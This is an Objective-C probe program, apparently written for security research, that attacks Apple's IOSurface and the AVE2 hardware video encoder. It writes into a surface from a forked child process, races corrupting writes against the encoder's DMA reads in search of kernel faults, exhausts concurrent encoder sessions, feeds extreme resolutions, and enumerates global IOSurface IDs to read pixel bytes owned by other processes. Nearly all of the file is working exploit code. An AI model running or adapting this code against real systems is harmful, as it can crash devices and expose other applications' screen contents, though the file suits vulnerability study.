/*
 * vt_iosurface_inject.m — Cross-process IOSurface injection into AVE2 encoder
 *
 * Tests whether a separate process can modify IOSurface pixel buffers while
 * the AVE2 hardware encoder is actively reading them, potentially causing
 * kernel-level issues in the encoder DMA path.
 *
 * Also tests: concurrent session exhaustion, oversized allocations,
 * and IOSurface race conditions.
 *
 * Build: clang -o vt_iosurface_inject vt_iosurface_inject.m -framework VideoToolbox \
 *        -framework CoreMedia -framework CoreVideo -framework CoreFoundation \
 *        -framework IOKit -framework IOSurface -fobjc-arc
 */

#import <VideoToolbox/VideoToolbox.h>
#import <CoreMedia/CoreMedia.h>
#import <CoreVideo/CoreVideo.h>
#import <CoreFoundation/CoreFoundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <mach/mach.h>
#include <sys/mman.h>
#include <pthread.h>

static int g_encoded_frames = 0;
static int g_encode_errors = 0;
static volatile int g_race_active = 0;

static void encode_callback(void *ref, void *srcRef, OSStatus status,
                             VTEncodeInfoFlags flags, CMSampleBufferRef buf) {
    g_encoded_frames++;
    if (status != 0) {
        g_encode_errors++;
        printf("  [!] Encode error on frame %d: status=%d\n", g_encoded_frames, (int)status);
    }
}

#pragma mark — Test 1: IOSurface cross-process lookup

static void test_iosurface_cross_process_lookup(void) {
    printf("\n=== Test 1: IOSurface Cross-Process Accessibility ===\n");

    // Create an IOSurface-backed pixel buffer
    NSDictionary *attrs = @{
        (id)kCVPixelBufferIOSurfacePropertiesKey: @{},
    };
    CVPixelBufferRef pb = NULL;
    CVPixelBufferCreate(NULL, 1920, 1080,
        kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
        (__bridge CFDictionaryRef)attrs, &pb);

    IOSurfaceRef surface = CVPixelBufferGetIOSurface(pb);
    uint32_t sid = IOSurfaceGetID(surface);
    printf("  Created IOSurface ID=%u, size=%zu\n", sid, IOSurfaceGetAllocSize(surface));

    // Fork and try to access from child
    pid_t pid = fork();
    if (pid == 0) {
        // Child process
        IOSurfaceRef looked = IOSurfaceLookup(sid);
        if (looked) {
            printf("  [CHILD] IOSurfaceLookup(%u) SUCCESS — cross-process access confirmed\n", sid);

            // Can we write to it?
            IOSurfaceLock(looked, 0, NULL);
            void *base = IOSurfaceGetBaseAddressOfPlane(looked, 0);
            if (base) {
                // Write a pattern
                memset(base, 0xDE, 64);
                printf("  [CHILD] Wrote 64 bytes to plane 0 — cross-process WRITE confirmed\n");
            }
            IOSurfaceUnlock(looked, 0, NULL);

            // Check properties
            printf("  [CHILD] Width=%zu Height=%zu Planes=%zu PixFmt=0x%x\n",
                   IOSurfaceGetWidth(looked),
                   IOSurfaceGetHeight(looked),
                   IOSurfaceGetPlaneCount(looked),
                   IOSurfaceGetPixelFormat(looked));

            CFRelease(looked);
        } else {
            printf("  [CHILD] IOSurfaceLookup(%u) FAILED\n", sid);
        }
        _exit(0);
    } else {
        int status;
        waitpid(pid, &status, 0);

        // Verify child wrote to our surface
        IOSurfaceLock(surface, kIOSurfaceLockReadOnly, NULL);
        uint8_t *base = IOSurfaceGetBaseAddressOfPlane(surface, 0);
        if (base && base[0] == 0xDE) {
            printf("  [PARENT] Confirmed: child's write visible in parent's mapping\n");
        } else {
            printf("  [PARENT] Child's write NOT visible (separate mapping or COW)\n");
        }
        IOSurfaceUnlock(surface, kIOSurfaceLockReadOnly, NULL);
    }

    CVPixelBufferRelease(pb);
}

#pragma mark — Test 2: Race condition during encoding

struct race_ctx {
    IOSurfaceRef surface;
    uint32_t surface_id;
};

static void *race_writer_thread(void *arg) {
    struct race_ctx *ctx = (struct race_ctx*)arg;

    // Look up the surface from this thread
    IOSurfaceRef surf = IOSurfaceLookup(ctx->surface_id);
    if (!surf) {
        printf("  [RACE] Lookup failed\n");
        return NULL;
    }

    int writes = 0;
    while (g_race_active) {
        // Write corrupted data while encoder might be DMA-reading
        IOSurfaceLock(surf, 0, NULL);
        void *base = IOSurfaceGetBaseAddressOfPlane(surf, 0);
        if (base) {
            // Write various patterns that might confuse the encoder
            uint8_t patterns[] = {0x00, 0xFF, 0x80, 0xAA, 0x55};
            memset(base, patterns[writes % 5], 4096);
            writes++;
        }
        IOSurfaceUnlock(surf, 0, NULL);
        // No sleep — maximize race window
    }

    printf("  [RACE] Writer did %d writes during encoding\n", writes);
    CFRelease(surf);
    return NULL;
}

static void test_iosurface_race_during_encode(void) {
    printf("\n=== Test 2: IOSurface Race During Hardware Encoding ===\n");

    // Create HW encoder
    CFMutableDictionaryRef spec = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_EnableHardwareAcceleratedVideoEncoder, kCFBooleanTrue);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_RequireHardwareAcceleratedVideoEncoder, kCFBooleanTrue);

    VTCompressionSessionRef session = NULL;
    OSStatus st = VTCompressionSessionCreate(NULL, 1920, 1080,
        kCMVideoCodecType_H264, spec, NULL, NULL, encode_callback, NULL, &session);
    CFRelease(spec);

    if (st != 0 || !session) {
        printf("  [!] Encoder creation failed: %d\n", (int)st);
        return;
    }

    VTSessionSetProperty(session, kVTCompressionPropertyKey_RealTime, kCFBooleanTrue);
    VTSessionSetProperty(session, kVTCompressionPropertyKey_AllowFrameReordering, kCFBooleanFalse);
    printf("  [+] Hardware encoder created\n");

    g_encoded_frames = 0;
    g_encode_errors = 0;

    // Create IOSurface-backed pixel buffers and race on them
    NSDictionary *attrs = @{
        (id)kCVPixelBufferIOSurfacePropertiesKey: @{},
    };

    for (int round = 0; round < 3; round++) {
        CVPixelBufferRef pb = NULL;
        CVPixelBufferCreate(NULL, 1920, 1080,
            kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
            (__bridge CFDictionaryRef)attrs, &pb);

        IOSurfaceRef surface = CVPixelBufferGetIOSurface(pb);
        uint32_t sid = IOSurfaceGetID(surface);

        // Fill with valid data
        CVPixelBufferLockBaseAddress(pb, 0);
        void *ybase = CVPixelBufferGetBaseAddressOfPlane(pb, 0);
        void *uvbase = CVPixelBufferGetBaseAddressOfPlane(pb, 1);
        if (ybase) memset(ybase, 0x80, CVPixelBufferGetBytesPerRowOfPlane(pb, 0) *
                          CVPixelBufferGetHeightOfPlane(pb, 0));
        if (uvbase) memset(uvbase, 0x80, CVPixelBufferGetBytesPerRowOfPlane(pb, 1) *
                           CVPixelBufferGetHeightOfPlane(pb, 1));
        CVPixelBufferUnlockBaseAddress(pb, 0);

        // Start race writer
        struct race_ctx ctx = { .surface = surface, .surface_id = sid };
        g_race_active = 1;
        pthread_t racer;
        pthread_create(&racer, NULL, race_writer_thread, &ctx);

        // Submit frame to encoder while racer modifies the surface
        CMTime pts = CMTimeMake(round * 1001, 30000);
        CMTime dur = CMTimeMake(1001, 30000);
        st = VTCompressionSessionEncodeFrame(session, pb, pts, dur, NULL, NULL, NULL);
        printf("  Round %d: submit status=%d (surface ID=%u)\n", round, (int)st, sid);

        // Let encoding happen while race is active
        usleep(50000); // 50ms

        g_race_active = 0;
        pthread_join(racer, NULL);

        CVPixelBufferRelease(pb);
    }

    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    printf("  Encoded: %d frames, errors: %d\n", g_encoded_frames, g_encode_errors);

    VTCompressionSessionInvalidate(session);
    CFRelease(session);
}

#pragma mark — Test 3: Concurrent session exhaustion

static void test_session_exhaustion(void) {
    printf("\n=== Test 3: Concurrent Encoder Session Exhaustion ===\n");

    CFMutableDictionaryRef spec = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_EnableHardwareAcceleratedVideoEncoder, kCFBooleanTrue);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_RequireHardwareAcceleratedVideoEncoder, kCFBooleanTrue);

    VTCompressionSessionRef sessions[64] = {0};
    int count = 0;

    for (int i = 0; i < 64; i++) {
        OSStatus st = VTCompressionSessionCreate(NULL, 1920, 1080,
            kCMVideoCodecType_H264, spec, NULL, NULL, encode_callback, NULL, &sessions[i]);
        if (st != 0) {
            printf("  Session %d failed: status=%d\n", i, (int)st);
            break;
        }
        count++;
    }

    printf("  [+] Created %d concurrent H264 HW encoder sessions\n", count);

    // Try encoding on all simultaneously
    NSDictionary *attrs = @{
        (id)kCVPixelBufferIOSurfacePropertiesKey: @{},
    };

    g_encoded_frames = 0;
    g_encode_errors = 0;

    int encode_success = 0;
    for (int i = 0; i < count && i < 16; i++) {
        CVPixelBufferRef pb = NULL;
        CVPixelBufferCreate(NULL, 1920, 1080,
            kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
            (__bridge CFDictionaryRef)attrs, &pb);

        if (pb) {
            CVPixelBufferLockBaseAddress(pb, 0);
            void *base = CVPixelBufferGetBaseAddressOfPlane(pb, 0);
            if (base) memset(base, 0x80, CVPixelBufferGetBytesPerRowOfPlane(pb, 0) *
                             CVPixelBufferGetHeightOfPlane(pb, 0));
            CVPixelBufferUnlockBaseAddress(pb, 0);

            CMTime pts = CMTimeMake(0, 30000);
            OSStatus st = VTCompressionSessionEncodeFrame(
                sessions[i], pb, pts, kCMTimeInvalid, NULL, NULL, NULL);
            if (st == 0) encode_success++;
            CVPixelBufferRelease(pb);
        }
    }

    // Flush all
    for (int i = 0; i < count && i < 16; i++) {
        VTCompressionSessionCompleteFrames(sessions[i], kCMTimeInvalid);
    }

    printf("  Encoded on %d/%d sessions, callbacks: %d, errors: %d\n",
           encode_success, count < 16 ? count : 16, g_encoded_frames, g_encode_errors);

    // Cleanup
    for (int i = 0; i < count; i++) {
        VTCompressionSessionInvalidate(sessions[i]);
        CFRelease(sessions[i]);
    }

    CFRelease(spec);
}

#pragma mark — Test 4: Extreme resolution / format edge cases

static void test_extreme_formats(void) {
    printf("\n=== Test 4: Extreme Resolution & Format Edge Cases ===\n");

    CFMutableDictionaryRef spec = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_EnableHardwareAcceleratedVideoEncoder, kCFBooleanTrue);

    struct { int w; int h; const char *desc; } resolutions[] = {
        {16, 16, "minimum 16x16"},
        {1, 1, "pathological 1x1"},
        {8192, 4320, "8K UHD"},
        {15360, 8640, "16K (extreme)"},
        {3, 3, "odd 3x3"},
        {1920, 1, "extreme aspect 1920x1"},
        {1, 1080, "extreme aspect 1x1080"},
        {4096, 2160, "4K DCI"},
    };

    for (int i = 0; i < 8; i++) {
        VTCompressionSessionRef session = NULL;
        OSStatus st = VTCompressionSessionCreate(NULL,
            resolutions[i].w, resolutions[i].h,
            kCMVideoCodecType_H264, spec, NULL, NULL, encode_callback, NULL, &session);
        printf("  %s (%dx%d): create=%d",
               resolutions[i].desc, resolutions[i].w, resolutions[i].h, (int)st);

        if (st == 0 && session) {
            // Check if HW accelerated
            CFBooleanRef hwAccel = NULL;
            VTSessionCopyProperty(session,
                kVTCompressionPropertyKey_UsingHardwareAcceleratedVideoEncoder,
                NULL, &hwAccel);
            if (hwAccel) {
                printf(" hw=%s", CFBooleanGetValue(hwAccel) ? "YES" : "NO");
                CFRelease(hwAccel);
            }

            // Try to encode a frame
            NSDictionary *attrs = @{
                (id)kCVPixelBufferIOSurfacePropertiesKey: @{},
            };
            CVPixelBufferRef pb = NULL;
            CVReturn cvr = CVPixelBufferCreate(NULL,
                resolutions[i].w, resolutions[i].h,
                kCVPixelFormatType_420YpCbCr8BiPlanarVideoRange,
                (__bridge CFDictionaryRef)attrs, &pb);

            if (cvr == 0 && pb) {
                IOSurfaceRef surf = CVPixelBufferGetIOSurface(pb);
                if (surf) printf(" iosurface=%u(%zu bytes)",
                    IOSurfaceGetID(surf), IOSurfaceGetAllocSize(surf));

                int prev = g_encoded_frames;
                CMTime pts = CMTimeMake(0, 30000);
                st = VTCompressionSessionEncodeFrame(session, pb, pts, kCMTimeInvalid, NULL, NULL, NULL);
                printf(" encode=%d", (int)st);
                if (st == 0) {
                    VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
                    printf(" frames=%d", g_encoded_frames - prev);
                }
                CVPixelBufferRelease(pb);
            } else {
                printf(" pixbuf_fail=%d", (int)cvr);
            }

            VTCompressionSessionInvalidate(session);
            CFRelease(session);
        }
        printf("\n");
    }

    CFRelease(spec);
}

#pragma mark — Test 5: IOSurface ID prediction / enumeration

static void test_iosurface_enumeration(void) {
    printf("\n=== Test 5: IOSurface Global ID Enumeration ===\n");

    // Try to look up IOSurface IDs that belong to other processes
    int found = 0;
    int total = 0;
    printf("  Scanning IOSurface IDs 1-100...\n");

    for (uint32_t sid = 1; sid <= 100; sid++) {
        IOSurfaceRef surf = IOSurfaceLookup(sid);
        if (surf) {
            found++;
            printf("  [+] ID=%3u: %zux%zu fmt=0x%x alloc=%zu inUse=%d planes=%zu\n",
                   sid,
                   IOSurfaceGetWidth(surf),
                   IOSurfaceGetHeight(surf),
                   IOSurfaceGetPixelFormat(surf),
                   IOSurfaceGetAllocSize(surf),
                   IOSurfaceIsInUse(surf),
                   IOSurfaceGetPlaneCount(surf));

            // Check if we can read pixel data
            IOReturn ret = IOSurfaceLock(surf, kIOSurfaceLockReadOnly, NULL);
            if (ret == kIOReturnSuccess) {
                void *base = IOSurfaceGetBaseAddress(surf);
                if (base) {
                    // Read first 16 bytes
                    uint8_t sample[16];
                    memcpy(sample, base, 16);
                    printf("         First 16 bytes: ");
                    for (int i = 0; i < 16; i++) printf("%02x", sample[i]);
                    printf("\n");
                }
                IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, NULL);
            }

            CFRelease(surf);
        }
        total++;
    }

    printf("  Found %d/%d IOSurfaces accessible\n", found, total);
}

int main(int argc, char *argv[]) {
    printf("=== IOSurface-AVE2 Cross-Process Injection Probe ===\n");
    printf("PID: %d  UID: %d\n", getpid(), getuid());

    // Test 1: Cross-process IOSurface access
    test_iosurface_cross_process_lookup();

    // Test 2: Race condition during HW encoding
    test_iosurface_race_during_encode();

    // Test 3: Concurrent session exhaustion
    test_session_exhaustion();

    // Test 4: Extreme resolutions
    test_extreme_formats();

    // Test 5: IOSurface enumeration
    test_iosurface_enumeration();

    printf("\n=== All tests complete ===\n");
    return 0;
}
